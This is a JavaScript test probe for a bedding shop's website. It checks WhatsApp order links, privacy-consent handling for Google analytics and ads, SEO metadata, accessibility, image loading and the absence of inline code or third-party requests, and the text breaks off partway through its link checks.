/* Test probe, part 2 of 2. Added to a page only by tools/test.ps1 (see probe-early.js).

   The address says which test to run:
     ?__t=<test>  &__run=<id of this test>  &__v=<what the test build has switched on>
     &__seed=<privacy choice saved beforehand>  &__x=<extra detail for the test>

   Each test notes a list of checks (name, passed or not, detail). runner.js collects
   them from window.__probeDone. A test never contacts Google or WhatsApp: test.ps1
   starts the browser so that it can only reach this computer. */
(function () {
  'use strict';

  var query = new URLSearchParams(location.search);
  var test = query.get('__t');
  if (!test) return;

  var run = query.get('__run') || 'r';
  var flags = (query.get('__v') || '').split('-');
  var extra = query.get('__x') || '';
  var seed = query.get('__seed') || 'clear';
  var log = window.__probe;
  var MZ = window.MZ || {};
  var doc = document;
  var MOVING = {};

  function has(flag) { return flags.indexOf(flag) >= 0; }
  var on = { live: has('live'), ga: has('ga'), gtm: has('gtm'), ads: has('ads'), priced: has('priced'), account: has('account'), verify: has('verify') };
  on.analytics = on.ga || on.gtm;
  on.optional = on.analytics || on.ads;

  // Made-up values that tools/test.ps1 puts in its temporary test builds. They are never in the real site.
  var SITE = 'https://www.example.com';
  var GA_ID = 'G-TEST000000';
  var GTM_ID = 'GTM-TEST000';
  var ADS_CLIENT = 'ca-pub-0000000000000000';
  var SLOTS = { 'home-mid': '1111111111', 'shop-after-collection': '2222222222', 'article-end': '3333333333' };
  var VERIFY_CODE = 'TESTCODE_abcdefghijklmnop_0123456789';

  // The shop's real WhatsApp number. Every WhatsApp link on the site must go here and nowhere else.
  var NUMBER = '923117464641';
  var WA = 'https://wa.me/' + NUMBER + '?text=';
  var NO_PRICE = 'Price on WhatsApp';
  var NO_SIZE = 'Choose a size to see what is in the pack.';

  /* ---------- keeping results, also across a reload ---------- */

  var stateKey = '__state_' + run;
  var out = null;
  try { out = JSON.parse(sessionStorage.getItem(stateKey) || 'null'); } catch (error) { out = null; }
  if (!out) out = { step: 0, checks: [], info: {}, memo: {} };
  var allow = { csp: [], errors: [], failed: [] };

  function check(name, ok, detail) {
    out.checks.push({ name: name, ok: !!ok, detail: ok || detail === undefined || detail === null ? '' : String(detail).slice(0, 900) });
    return !!ok;
  }

  function equal(name, actual, expected) {
    var same = actual === expected;
    return check(name, same, same ? '' : 'expected ' + JSON.stringify(expected) + ' but found ' + JSON.stringify(actual));
  }

  function unexpected(list, allowed) {
    return list.filter(function (item) { return !allowed.some(function (pattern) { return pattern.test(item); }); });
  }

  function closingChecks(label) {
    var where = label ? ' (' + label + ')' : '';
    var blocked = unexpected(log.csp, allow.csp);
    var errors = unexpected(log.errors, allow.errors);
    var failed = unexpected(log.failed, allow.failed);
    check('nothing on the page was blocked by the security policy' + where, blocked.length === 0, blocked.join(' | '));
    check('no script errors' + where, errors.length === 0, errors.join(' | '));
    check('every file loaded' + where, failed.length === 0, failed.join(' | '));
    check('no injected text was run as code' + where, window.__xss === undefined, 'window.__xss = ' + window.__xss);
  }

  function finish() {
    closingChecks(out.step ? 'last page' : '');
    sessionStorage.removeItem(stateKey);
    window.__probeDone = { checks: out.checks, info: out.info };
  }

  // Call just before the page is left or reloaded; the next page carries on from the next step.
  function beforeLeaving() {
    closingChecks('page ' + (out.step + 1));
    out.step++;
    sessionStorage.setItem(stateKey, JSON.stringify(out));
    return MOVING;
  }

  /* ---------- small helpers ---------- */

  function $(id) { return doc.getElementById(id); }
  function all(selector, root) { return Array.prototype.slice.call((root || doc).querySelectorAll(selector)); }
  function text(node) { return node ? (node.textContent || '').replace(/\s+/g, ' ').trim() : ''; }
  function attr(selector, name) { var node = doc.querySelector(selector); return node ? (node.getAttribute(name) || '') : ''; }
  function wait(ms) { return new Promise(function (resolve) { setTimeout(resolve, ms); }); }
  function frames() { return new Promise(function (resolve) { requestAnimationFrame(function () { requestAnimationFrame(function () { setTimeout(resolve, 20); }); }); }); }

  function until(condition, limit) {
    var started = Date.now();
    return new Promise(function (resolve) {
      (function poll() {
        var ok = false;
        try { ok = condition(); } catch (error) { ok = false; }
        if (ok) return resolve(true);
        if (Date.now() - started > limit) return resolve(false);
        setTimeout(poll, 40);
      })();
    });
  }

  function shown(node) {
    if (!node) return false;
    if (node.checkVisibility) {
      return node.checkVisibility({ checkOpacity: true, checkVisibilityCSS: true, opacityProperty: true, visibilityProperty: true });
    }
    return node.getClientRects().length > 0 && getComputedStyle(node).visibility !== 'hidden';
  }

  function describe(node) {
    if (!node) return '(nothing)';
    var label = node.tagName.toLowerCase();
    if (node.id) label += '#' + node.id;
    else if (typeof node.className === 'string' && node.className) label += '.' + node.className.trim().split(/\s+/).join('.');
    var words = text(node).slice(0, 40);
    return words ? label + ' "' + words + '"' : label;
  }

  // True when the middle of the element can really be tapped (nothing else lies on top of it).
  function onTop(node) {
    var box = node.getBoundingClientRect();
    var hit = doc.elementFromPoint(box.left + box.width / 2, box.top + box.height / 2);
    return !!hit && (hit === node || node.contains(hit));
  }

  function byId(list, id) {
    for (var i = 0; i < list.length; i++) if (list[i].id === id) return list[i];
    return null;
  }

  function jump(y) { window.scrollTo({ top: y, left: 0, behavior: 'instant' }); }

  // Scrolls through the whole page so that pictures which load late have loaded.
  async function showWholePage() {
    var step = Math.max(200, Math.round(innerHeight * 0.7));
    for (var y = 0; y < doc.documentElement.scrollHeight; y += step) { jump(y); await wait(30); }
    jump(doc.documentElement.scrollHeight);
    await until(function () { return all('img').filter(shown).every(function (img) { return img.complete; }); }, 6000);
    jump(0);
    await wait(60);
  }

  /* ---------- WhatsApp links ---------- */

  // A link is acceptable only if it opens wa.me with the shop's number and carries nothing but the message.
  function isShopLink(href) {
    if (typeof href !== 'string' || href.indexOf(WA) !== 0) return false;
    var url;
    try { url = new URL(href); } catch (error) { return false; }
    var names = [];
    url.searchParams.forEach(function (value, name) { names.push(name); });
    return url.protocol === 'https:' && url.hostname === 'wa.me' && url.pathname === '/' + NUMBER &&
      !url.hash && !url.username && !url.port && names.length === 1 && names[0] === 'text' && url.searchParams.get('text').length > 0;
  }

  function messageOf(href) {
    try { return new URL(href).searchParams.get('text') || ''; } catch (error) { return ''; }
  }

  function rupees(amount) { return 'Rs. ' + Number(amount).toLocaleString('en-US'); }
  function priced(value) { return typeof value === 'number' && value > 0; }

  function priceLabel(product, size) {
    if (size) return priced(product.prices[size.id]) ? rupees(product.prices[size.id]) : NO_PRICE;
    var set = MZ.sizes.map(function (s) { return product.prices[s.id]; }).filter(priced);
    if (!set.length) return NO_PRICE;
    var low = Math.min.apply(null, set);
    var high = Math.max.apply(null, set);
    return (set.length === MZ.sizes.length && low === high ? '' : 'From ') + rupees(low);
  }

  function orderText(product, size, more) {
    more = more || {};
    var lines = [MZ.messages.orderIntro, ''];
    lines.push('Design: ' + (product ? product.number + ' (' + product.name + ')' : 'not sure yet'));
    lines.push('Size: ' + (size ? size.name + ', ' + size.sheet : 'not sure yet'));
    if (more.quantity) lines.push('Quantity: ' + more.quantity);
    var price = product && size ? product.prices[size.id] : null;
    if (priced(price)) lines.push('Price: ' + rupees(price) + (more.quantity > 1 ? ' each' : ''));
    if (more.name) lines.push('Name: ' + more.name);
    if (more.note) lines.push('Message: ' + more.note);
    if (more.url) lines.push('', more.url);
    return lines.join('\n');
  }

  function pageAddress(product) { return on.live ? SITE + '/' + product.path : ''; }

  /* ---------- Google's data layer ---------- */

  function layer() {
    return (window.dataLayer || []).map(function (entry) {
      return Object.prototype.toString.call(entry) === '[object Arguments]' ? Array.prototype.slice.call(entry) : entry;
    });
  }

  // The details sent with each event of that name, whichever way they were sent (gtag or Tag Manager).
  function eventsNamed(name) {
    var found = [];
    layer().forEach(function (entry) {
      if (Array.isArray(entry)) {
        if (entry[0] === 'event' && entry[1] === name) found.push(entry[2] || {});
      } else if (entry && entry.event === name) {
        var details = {};
        Object.keys(entry).forEach(function (key) { if (key !== 'event') details[key] = entry[key]; });
        found.push(details);
      }
    });
    return found;
  }

  function anyEvents() {
    return layer().filter(function (entry) {
      if (Array.isArray(entry)) return entry[0] === 'event';
      return entry && entry.event && entry.event !== 'gtm.js';
    });
  }

  function googleScripts() {
    return all('script[src]').map(function (script) { return script.src; }).filter(function (src) {
      return /google|doubleclick|gstatic/.test(src);
    });
  }

  function savedChoice() {
    try { return JSON.parse(localStorage.getItem('mz-consent') || 'null'); } catch (error) { return 'unreadable'; }
  }

  function purposeText() {
    if (on.analytics && on.ads) return 'to see how the site is used and to show advertisements';
    return on.ads ? 'to show advertisements' : 'to see how the site is used';
  }

  // Checks everything that should be true after a privacy choice has taken effect.
  function expectOutcome(label, want) {
    var analytics = !!(want.analytics && on.analytics);
    var ads = !!(want.ads && on.ads);
    allow.failed.push(/googletagmanager\.com|googlesyndication\.com/);   // the test browser cannot reach Google, on purpose

    check(label + ': the privacy bar is not showing', !doc.querySelector('.consent'));
    equal(label + ': no room is kept for the bar', getComputedStyle(doc.body).paddingBottom, '0px');

    var entries = layer();
    var consents = entries.filter(function (entry) { return Array.isArray(entry) && entry[0] === 'consent'; });
    var first = consents[0];
    var last = consents[consents.length - 1];
    var denied = function (value) { return value === 'denied'; };
    check(label + ': Google is first told that everything is refused',
      !!first && first[1] === 'default' && ['analytics_storage', 'ad_storage', 'ad_user_data', 'ad_personalization'].every(function (key) { return denied(first[2][key]); }),
      JSON.stringify(first));
    check(label + ': then told exactly what was chosen',
      !!last && last[1] === 'update' && last[2].analytics_storage === (analytics ? 'granted' : 'denied') &&
      ['ad_storage', 'ad_user_data', 'ad_personalization'].every(function (key) { return last[2][key] === (ads ? 'granted' : 'denied'); }),
      JSON.stringify(last));

    var firstStart = -1;
    entries.forEach(function (entry, index) {
      var starts = Array.isArray(entry) ? (entry[0] === 'js' || entry[0] === 'config' || entry[0] === 'event') : !!(entry && entry.event);
      if (starts && firstStart < 0) firstStart = index;
    });
    check(label + ': the refusal is recorded before any Google code starts', firstStart < 0 || entries.indexOf(first) < firstStart);

    var tagScripts = googleScripts().filter(function (src) { return /googletagmanager\.com/.test(src); });
    if (analytics) {
      var wanted = on.gtm ? 'https://www.googletagmanager.com/gtm.js?id=' + GTM_ID : 'https://www.googletagmanager.com/gtag/js?id=' + GA_ID;
      check(label + ': the analytics script is asked for once', tagScripts.length === 1 && tagScripts[0] === wanted, tagScripts.join(' , '));
      if (on.gtm) {
        check(label + ': Tag Manager is started', entries.some(function (entry) { return entry && !Array.isArray(entry) && entry.event === 'gtm.js' && typeof entry['gtm.start'] === 'number'; }));
      } else {
        check(label + ': Analytics is started with the ID from the settings',
          entries.some(function (entry) { return Array.isArray(entry) && entry[0] === 'config' && entry[1] === GA_ID; }) &&
          entries.some(function (entry) { return Array.isArray(entry) && entry[0] === 'js'; }));
      }
    } else {
      check(label + ': no analytics script is asked for', tagScripts.length === 0, tagScripts.join(' , '));
      check(label + ': nothing is sent to analytics', anyEvents().length === 0 &&
        !entries.some(function (entry) { return Array.isArray(entry) ? (entry[0] === 'js' || entry[0] === 'config') : (entry && entry.event === 'gtm.js'); }),
        JSON.stringify(entries).slice(0, 300));
    }

    var slots = all('.ad-slot[data-ad]');
    var adScripts = googleScripts().filter(function (src) { return /adsbygoogle/.test(src); });
    if (ads && slots.length) {
      var wantedAd = 'https://pagead2.googlesyndication.com/pagead/js/adsbygoogle.js?client=' + ADS_CLIENT;
      check(label + ': the advertising script is asked for once', adScripts.length === 1 && adScripts[0] === wantedAd, adScripts.join(' , '));
      var element = doc.querySelector('script[src*="adsbygoogle"]');
      equal(label + ': the advertising script is loaded the way AdSense asks (crossorigin)', element ? element.getAttribute('crossorigin') : '', 'anonymous');
      slots.forEach(function (slot) {
        var name = slot.getAttribute('data-ad');
        var units = all('ins.adsbygoogle', slot);
        check(label + ': the "' + name + '" placement is showing', shown(slot) && !slot.hidden);
        check(label + ': the "' + name + '" placement holds one ad unit with the right numbers',
          units.length === 1 && units[0].getAttribute('data-ad-client') === ADS_CLIENT && units[0].getAttribute('data-ad-slot') === SLOTS[name],
          units.map(function (unit) { return unit.outerHTML; }).join(' '));
        check(label + ': the "' + name + '" placement is labelled "Advertisement"', shown(slot.querySelector('.ad-slot__label')) && text(slot.querySelector('.ad-slot__label')) === 'Advertisement');
      });
      equal(label + ': one request to fill each placement', (window.adsbygoogle || []).length, slots.length);
    } else {
      check(label + ': no advertising script is asked for', adScripts.length === 0, adScripts.join(' , '));
      check(label + ': no advertisement placement is showing', slots.every(function (slot) { return slot.hidden && !shown(slot); }) && all('ins.adsbygoogle').length === 0);
    }
  }

  function expectNothingStarted(label) {
    check(label + ': no Google script is asked for', googleScripts().length === 0, googleScripts().join(' , '));
    check(label + ': nothing has been handed to Google', layer().length === 0, JSON.stringify(layer()).slice(0, 300));
    check(label + ': no advertisement placement is showing', all('.ad-slot').every(function (slot) { return slot.hidden && !shown(slot); }) && all('ins.adsbygoogle').length === 0);
    check(label + ': no cookie has been set', doc.cookie === '', doc.cookie);
  }

  function expectSaved(label, want) {
    var saved = savedChoice();
    check(label + ': the choice is saved on this device', !!saved && saved.v === 1 && typeof saved.t === 'number' &&
      saved.analytics === !!(want.analytics && on.analytics) && saved.ads === !!(want.ads && on.ads), JSON.stringify(saved));
    check(label + ': nothing else is saved with it', !!saved && Object.keys(saved).sort().join(',') === 'ads,analytics,t,v' &&
      Object.keys(localStorage).join(',') === 'mz-consent', Object.keys(localStorage).join(','));
  }

  function barButton(label) {
    return all('.consent button').filter(function (button) { return text(button) === label; })[0];
  }

  function dialogButton(label) {
    return all('dialog.prefs button').filter(function (button) { return text(button) === label; })[0];
  }

  /* ---------- colour contrast ---------- */

  function parseColor(value) {
    var match = /^rgba?\(([^)]+)\)$/.exec(value);
    if (match) {
      var parts = match[1].split(/[\s,\/]+/).filter(Boolean).map(parseFloat);
      return [parts[0], parts[1], parts[2], parts.length > 3 ? parts[3] : 1];
    }
    match = /^color\(srgb ([^)]+)\)$/.exec(value);
    if (match) {
      var bits = match[1].split(/[\s\/]+/).filter(Boolean).map(parseFloat);
      return [bits[0] * 255, bits[1] * 255, bits[2] * 255, bits.length > 3 ? bits[3] : 1];
    }
    return null;
  }

  function blend(top, bottom) {
    var a = top[3];
    return [top[0] * a + bottom[0] * (1 - a), top[1] * a + bottom[1] * (1 - a), top[2] * a + bottom[2] * (1 - a), 1];
  }

  function luminance(color) {
    var parts = [color[0], color[1], color[2]].map(function (value) {
      value /= 255;
      return value <= 0.03928 ? value / 12.92 : Math.pow((value + 0.055) / 1.055, 2.4);
    });
    return 0.2126 * parts[0] + 0.7152 * parts[1] + 0.0722 * parts[2];
  }

  function contrast(a, b) {
    var la = luminance(a);
    var lb = luminance(b);
    return (Math.max(la, lb) + 0.05) / (Math.min(la, lb) + 0.05);
  }

  // The colour behind an element, or null when a picture or gradient is behind it (not judged here).
  function backdrop(node) {
    var layers = [];
    for (var current = node; current && current.nodeType === 1; current = current.parentElement) {
      var style = getComputedStyle(current);
      if (style.backgroundImage && style.backgroundImage !== 'none') return null;
      var color = parseColor(style.backgroundColor);
      if (color && color[3] > 0) {
        layers.push(color);
        if (color[3] >= 1) break;
      }
    }
    var base = [255, 255, 255, 1];
    for (var i = layers.length - 1; i >= 0; i--) base = blend(layers[i], base);
    return base;
  }

  function contrastProblems() {
    var problems = {};
    var judged = 0;
    var skipped = 0;
    var walker = doc.createTreeWalker(doc.body, NodeFilter.SHOW_TEXT);
    var node;
    while ((node = walker.nextNode())) {
      if (!node.nodeValue.trim()) continue;
      var element = node.parentElement;
      if (!element || !shown(element) || element.closest('script, style, noscript, svg, [disabled], option')) continue;
      var style = getComputedStyle(element);
      var behind = backdrop(element);
      var color = parseColor(style.color);
      var faded = false;
      for (var up = element; up && up.nodeType === 1; up = up.parentElement) {
        if (parseFloat(getComputedStyle(up).opacity) < 1) faded = true;
      }
      if (!behind || !color || faded) { skipped++; continue; }
      judged++;
      var size = parseFloat(style.fontSize);
      var heavy = parseInt(style.fontWeight, 10) >= 700;
      var need = size >= 24 || (size >= 18.66 && heavy) ? 3 : 4.5;
      var value = contrast(blend(color, behind), behind);
      if (value < need) {
        var key = style.color + ' on ' + behind.map(Math.round).slice(0, 3).join(',') + ' at ' + Math.round(size) + 'px';
        if (!problems[key]) problems[key] = key + ' = ' + value.toFixed(2) + ' (needs ' + need + '): ' + describe(element);
      }
    }
    return { problems: Object.keys(problems).map(function (key) { return problems[key]; }), judged: judged, skipped: skipped };
  }

  /* ---------- names that screen readers announce ---------- */

  function nameOf(node) {
    var label = node.getAttribute('aria-label');
    if (label && label.trim()) return label.trim();
    var by = node.getAttribute('aria-labelledby');
    if (by) {
      var joined = by.split(/\s+/).map(function (id) { return text($(id)); }).join(' ').trim();
      if (joined) return joined;
    }
    if (node.labels && node.labels.length) {
      var fromLabels = Array.prototype.map.call(node.labels, text).join(' ').trim();
      if (fromLabels) return fromLabels;
    }
    if (/^(INPUT|SELECT|TEXTAREA)$/.test(node.tagName)) return node.getAttribute('title') || '';
    var own = text(node);
    if (own) return own;
    var picture = node.querySelector('img[alt]');
    return picture ? picture.alt.trim() : '';
  }

  /* ---------- reading a page of the site without showing it ---------- */

  async function lookUp(path) {
    var key = '__page:' + path;
    var saved = sessionStorage.getItem(key);
    if (saved) return JSON.parse(saved);
    var result = { ok: false, redirected: false, ids: [], h1: '' };
    try {
      var response = await fetch(path, { cache: 'no-store' });
      result.ok = response.ok;
      result.redirected = response.redirected;
      if (response.ok && /html/.test(response.headers.get('content-type') || '')) {
        var parsed = new DOMParser().parseFromString(await response.text(), 'text/html');
        result.ids = all('[id]', parsed).map(function (node) { return node.id; });
        result.h1 = text(parsed.querySelector('h1'));
      }
    } catch (error) { result.ok = false; }
    sessionStorage.setItem(key, JSON.stringify(result));
    return result;
  }

  var tests = {};

  /* =====================================================================
     facts: everything that can be checked on a page just by looking at it
     ===================================================================== */

  tests.facts = async function () {
    var info = out.info;
    var root = doc.documentElement;
    var path = location.pathname;
    var phone = innerWidth < 700;

    await wait(200);
    info.lcp = log.lcp;   // noted before the test scrolls the page

    if (path === '/') {
      var config = MZ.config || {};
      equal('test build: web address', MZ.siteUrl || '', on.live ? SITE : '');
      equal('test build: analytics ID', config.ga4 || '', on.ga ? GA_ID : '');
      equal('test build: Tag Manager ID', config.gtm || '', on.gtm ? GTM_ID : '');
      equal('test build: advertising ID', config.adsClient || '', on.ads ? ADS_CLIENT : '');
      equal('the page scripts know the shop\'s WhatsApp number', MZ.whatsapp, NUMBER);
    }

    /* ----- what search engines and link previews read ----- */
    info.title = doc.title;
    info.description = attr('meta[name="description"]', 'content');
    info.canonical = attr('link[rel="canonical"]', 'href');
    info.robots = attr('meta[name="robots"]', 'content');
    info.h1 = text(doc.querySelector('h1'));
    var hidden = /noindex/.test(info.robots);

    check('the title is a sensible length (10 to 70 characters)', info.title.length >= 10 && info.title.length <= 70, info.title.length + ': ' + info.title);
    check('the description is a sensible length (70 to 170 characters)', info.description.length >= 70 && info.description.length <= 170, info.description.length + ': ' + info.description);
    equal('only one title', all('title').length, 1);
    equal('only one description', all('meta[name="description"]').length, 1);
    equal('the page language is set', root.lang, 'en');
    check('the page tells phones how wide it is', /width=device-width/.test(attr('meta[name="viewport"]', 'content')));
    equal('the page states its character set first', doc.head.firstElementChild.getAttribute('charset') || (doc.head.children[1] && doc.head.children[1].getAttribute('charset')) || '', 'utf-8');

    if (hidden) {
      equal('a page kept out of search has no canonical address', info.canonical, '');
    } else {
      equal('one canonical address', all('link[rel="canonical"]').length, 1);
      equal('the canonical address is the page itself, without anything after a ?', info.canonical, (on.live ? SITE : '') + path);
    }

    equal('link preview: title matches', attr('meta[property="og:title"]', 'content'), info.title);
    equal('link preview: description matches', attr('meta[property="og:description"]', 'content'), info.description);
    equal('link preview: site name', attr('meta[property="og:site_name"]', 'content'), 'MZ Bedding Store');
    check('link preview: type is set', /^(website|article)$/.test(attr('meta[property="og:type"]', 'content')));
    if (on.live && !hidden) {
      equal('link preview: address', attr('meta[property="og:url"]', 'content'), SITE + path);
      var preview = attr('meta[property="og:image"]', 'content');
      check('link preview: picture has a full address', preview.indexOf(SITE + '/images/') === 0, preview);
      if (preview.indexOf(SITE) === 0) {
        var found = await lookUp(preview.slice(SITE.length));
        check('link preview: the picture exists', found.ok, preview);
      }
      check('link preview: picture size and description are given',
        +attr('meta[property="og:image:width"]', 'content') >= 600 && +attr('meta[property="og:image:height"]', 'content') >= 315 && attr('meta[property="og:image:alt"]', 'content').length > 10);
      equal('link preview: large card for X/Twitter', attr('meta[name="twitter:card"]', 'content'), 'summary_large_image');
    } else {
      equal('link preview: no address or picture until the web address is known', attr('meta[property="og:url"]', 'content') + attr('meta[property="og:image"]', 'content'), '');
      equal('link preview: small card for X/Twitter', attr('meta[name="twitter:card"]', 'content'), 'summary');
    }
    equal(on.verify ? 'the Search Console code from the settings is on the home page only' : 'no Search Console code is made up',
      attr('meta[name="google-site-verification"]', 'content'), on.verify && path === '/' ? VERIFY_CODE : '');
    equal('advertising account tag', attr('meta[name="google-adsense-account"]', 'content'), on.ads || on.account ? ADS_CLIENT : '');
    equal('the privacy bar shows only when there is something to ask about', !!doc.querySelector('.consent'), on.optional);
    check('advertisement placements stay hidden and empty until there is a "yes"', all('.ad-slot').every(function (slot) { return slot.hidden && !shown(slot) && !slot.querySelector('ins, iframe, script'); }));

    /* ----- headings and page structure ----- */
    equal('exactly one main heading (h1)', all('h1').length, 1);
    var previous = 0;
    var jumps = [];
    all('h1, h2, h3, h4, h5, h6').filter(shown).forEach(function (heading) {
      var level = +heading.tagName.charAt(1);
      if (previous && level > previous + 1) jumps.push('h' + previous + ' then h' + level + ' "' + text(heading).slice(0, 30) + '"');
      previous = level;
    });
    check('headings go down one level at a time', jumps.length === 0, jumps.join('; '));
    check('the first heading is the main heading', all('h1, h2, h3').filter(shown)[0] === doc.querySelector('h1'));
    equal('one header, one main area, one footer', all('body > header').length + '/' + all('main').length + '/' + all('body > footer').length, '1/1/1');
    var navLabels = all('nav').map(function (nav) { return nav.getAttribute('aria-label') || ''; });
    check('every group of links has its own name', navLabels.every(Boolean) && navLabels.filter(function (label, index) { return navLabels.indexOf(label) !== index; }).length === 0, navLabels.join(', '));
    var ids = all('[id]').map(function (node) { return node.id; });
    var repeated = ids.filter(function (id, index) { return ids.indexOf(id) !== index; });
    check('no id is used twice', repeated.length === 0, repeated.join(', '));

    /* ----- pictures ----- */
    await showWholePage();
    var images = all('img');
    var drawn = images.filter(shown);
    info.images = drawn.length;
    var broken = drawn.filter(function (img) { return !(img.complete && img.naturalWidth > 0); }).map(function (img) { return img.currentSrc || img.src; });
    check('every picture loads', broken.length === 0, broken.join(', '));
    var noAlt = images.filter(function (img) { return !img.hasAttribute('alt'); }).map(function (img) { return img.getAttribute('src'); });
    check('every picture has alt text (empty only for decoration)', noAlt.length === 0, noAlt.join(', '));
    var blankAlt = images.filter(function (img) {
      if (img.getAttribute('alt')) return false;
      var link = img.closest('a, button');
      return link ? !nameOf(link) : !img.closest('.brand, .pd__thumb');
    }).map(function (img) { return img.getAttribute('src'); });
    check('a picture with empty alt text is only ever decoration', blankAlt.length === 0, blankAlt.join(', '));
    var noSize = images.filter(function (img) { return !(+img.getAttribute('width') > 0 && +img.getAttribute('height') > 0); }).map(function (img) { return img.getAttribute('src'); });
    check('every picture states its width and height (no jumping while loading)', noSize.length === 0, noSize.join(', '));

    var wrongShape = [];
    var soft = [];
    var wrongPick = [];
    drawn.forEach(function (img) {
      if (!img.naturalWidth) return;
      var file = (img.currentSrc || img.src).split('/').pop();
      var declaredW = +img.getAttribute('width');
      var declaredH = +img.getAttribute('height');
      all('source', img.parentElement && img.parentElement.tagName === 'PICTURE' ? img.parentElement : img).forEach(function (source) {
        if ((source.getAttribute('srcset') || '').indexOf(file) >= 0 && +source.getAttribute('width') > 0) {
          declaredW = +source.getAttribute('width');
          declaredH = +source.getAttribute('height');
        }
      });
      var real = img.naturalWidth / img.naturalHeight;
      if (Math.abs(declaredW / declaredH - real) / real > 0.03) wrongShape.push(file + ' says ' + declaredW + 'x' + declaredH + ' but is ' + img.naturalWidth + 'x' + img.naturalHeight);

      var fileWidth = +((/-(\d+)\.(?:jpg|webp|png)$/.exec(file) || [])[1] || img.naturalWidth);
      var box = img.getBoundingClientRect();
      // A picture that fills its box by cropping is drawn wider than the box when the box is the taller shape.
      var drawnWidth = getComputedStyle(img).objectFit === 'cover' ? Math.max(box.width, box.height * real) : box.width;
      var needed = drawnWidth * (window.devicePixelRatio || 1);
      var widths = ((img.getAttribute('srcset') || '').match(/ (\d+)w/g) || []).map(function (part) { return parseInt(part, 10); });
      if (needed > 0 && fileWidth < needed * 0.9) {
        if (widths.some(function (width) { return width > fileWidth; })) wrongPick.push(file + ' shown ' + Math.round(box.width) + 'px wide while a larger copy exists');
        else soft.push(file + ' (' + fileWidth + 'px) shown ' + Math.round(box.width) + 'px wide');
      }
    });
    check('width and height match each picture\'s real shape', wrongShape.length === 0, wrongShape.join('; '));
    check('the browser is told the right display size, so it fetches a sharp enough copy', wrongPick.length === 0, wrongPick.join('; '));
    info.softPictures = soft;

    var lcp = info.lcp;
    if (lcp && lcp.what === 'img') {
      var main = images.filter(function (img) { return (img.currentSrc || img.src) === lcp.file; })[0];
      check('the largest picture on the first screen is not held back', !!main && main.getAttribute('loading') !== 'lazy', lcp.file);
      info.lcpPriority = main ? (main.getAttribute('fetchpriority') || 'not set') : 'not found';
    }
    var first = images.filter(shown).filter(function (img) { var box = img.getBoundingClientRect(); return box.top + window.scrollY < innerHeight && box.height > 80; });
    info.heldBackOnFirstScreen = first.filter(function (img) { return img.getAttribute('loading') === 'lazy'; }).map(function (img) { return (img.currentSrc || img.src).split('/').pop(); });
    info.lazyPictures = images.filter(function (img) { return img.getAttribute('loading') === 'lazy'; }).length;
    info.cls = Math.round(log.cls * 1000) / 1000;
    info.shifts = log.shifts;
    check('the page does not jump about while it loads (layout shift 0.1 or less)', log.cls <= 0.1, 'measured ' + info.cls + ': ' + JSON.stringify(log.shifts).slice(0, 400));

    /* ----- fits the screen ----- */
    info.width = innerWidth;
    var overflow = root.scrollWidth - root.clientWidth;
    var wide = [];
    if (overflow > 0) {
      all('body *').forEach(function (node) {
        if (wide.length >= 6 || !shown(node) || node.closest('.table-scroll')) return;
        if (node.getBoundingClientRect().right > root.clientWidth + 1) wide.push(describe(node));
      });
    }
    check('nothing sticks out past the side of the screen', overflow <= 0, overflow + 'px: ' + wide.join(' | '));
    var cut = all('a, button, label, h1, h2, h3, p, li, span, dd, dt, th, td').filter(shown).filter(function (node) {
      var style = getComputedStyle(node);
      return /hidden|clip/.test(style.overflowX) && node.scrollWidth > node.clientWidth + 1 && !!text(node);
    }).map(describe);
    check('no text is cut off', cut.length === 0, cut.slice(0, 5).join(' | '));
    var tables = all('table').filter(shown).filter(function (table) {
      return table.getBoundingClientRect().width > root.clientWidth && !table.closest('.table-scroll');
    });
    check('a wide table can be scrolled sideways inside its own box', tables.length === 0, tables.map(describe).join(', '));

    /* ----- nothing from other companies, nothing stored ----- */
    var outside = [];
    all('script[src], img[src], iframe[src], source[srcset], video, audio, object, embed, link[href]').forEach(function (node) {
      if (node.tagName === 'LINK' && !/stylesheet|preload|modulepreload|prefetch|preconnect|dns-prefetch|icon|manifest/.test(node.rel)) return;
      var raw = node.getAttribute('src') || node.getAttribute('href') || node.getAttribute('data') || (node.getAttribute('srcset') || '').trim().split(/\s+/)[0];
      if (!raw) return;
      try { if (new URL(raw, location.href).origin !== location.origin) outside.push(node.tagName.toLowerCase() + ' ' + raw); } catch (error) { outside.push(raw); }
    });
    check('nothing is loaded from another company\'s server before a privacy choice', outside.length === 0, outside.join(', '));
    var fetched = performance.getEntriesByType('resource').map(function (entry) { return entry.name; }).filter(function (name) {
      try { return new URL(name).origin !== location.origin; } catch (error) { return true; }
    });
    check('the browser fetched nothing from another server', fetched.length === 0, fetched.join(', '));
    check('no cookie is set', doc.cookie === '', doc.cookie);
    check('nothing is saved in the browser', Object.keys(localStorage).length === 0, Object.keys(localStorage).join(', '));
    var session = Object.keys(sessionStorage).filter(function (key) { return key.indexOf('__') !== 0; });
    check('nothing is saved for the visit either', session.length === 0, session.join(', '));
    check('pages do not use data: pictures', images.every(function (img) { return !/^data:/.test(img.getAttribute('src') || ''); }));

    /* ----- no code written into the page itself (what the security policy relies on) ----- */
    var styled = all('[style]').filter(function (node) { return node !== root; }).map(describe);
    check('no element carries its own style attribute', styled.length === 0, styled.slice(0, 5).join(', '));
    var inlineScripts = all('script').filter(function (script) { return !script.src && !/ld\+json/.test(script.type); });
    check('no script is written into the page', inlineScripts.length === 0, inlineScripts.length + ' found');
    equal('no style block is written into the page', all('style').length, 0);
    var handlers = [];
    all('*').forEach(function (node) {
      Array.prototype.forEach.call(node.attributes, function (attribute) {
        if (/^on/i.test(attribute.name)) handlers.push(describe(node) + ' ' + attribute.name);
      });
    });
    check('no element carries an on-click style attribute', handlers.length === 0, handlers.slice(0, 5).join(', '));
    var pageScripts = all('script[src]').map(function (script) { return new URL(script.src).pathname; }).filter(function (name) { return name.indexOf('/__test/') !== 0; });
    equal('the page loads exactly its three scripts, in order', pageScripts.join(' '), '/js/data.js /js/privacy.js /js/site.js');
    check('the scripts do not hold up the page (defer)', all('script[src]').every(function (script) { return script.defer || script.async || new URL(script.src).pathname.indexOf('/__test/') === 0; }));

    /* ----- links ----- */
    var links = all('a[href]');
    var unsafeTabs = links.filter(function (link) { return link.target === '_blank' && !/\bnoopener\b/.test(link.rel); }).map(describe);
    check('every link that opens a new tab is cut off from this page (noopener)', unsafeTabs.length === 0, unsafeTabs.join(', '));
    var kinds = {};
    var strange = [];
    var external = {};
    var whatsapp = [];
    var inside = {};
    links.forEach(function (link) {
      var url;
      try { url = new URL(link.href, location.href); } catch (error) { strange.push(link.getAttribute('href')); return; }
      kinds[url.protocol] = true;
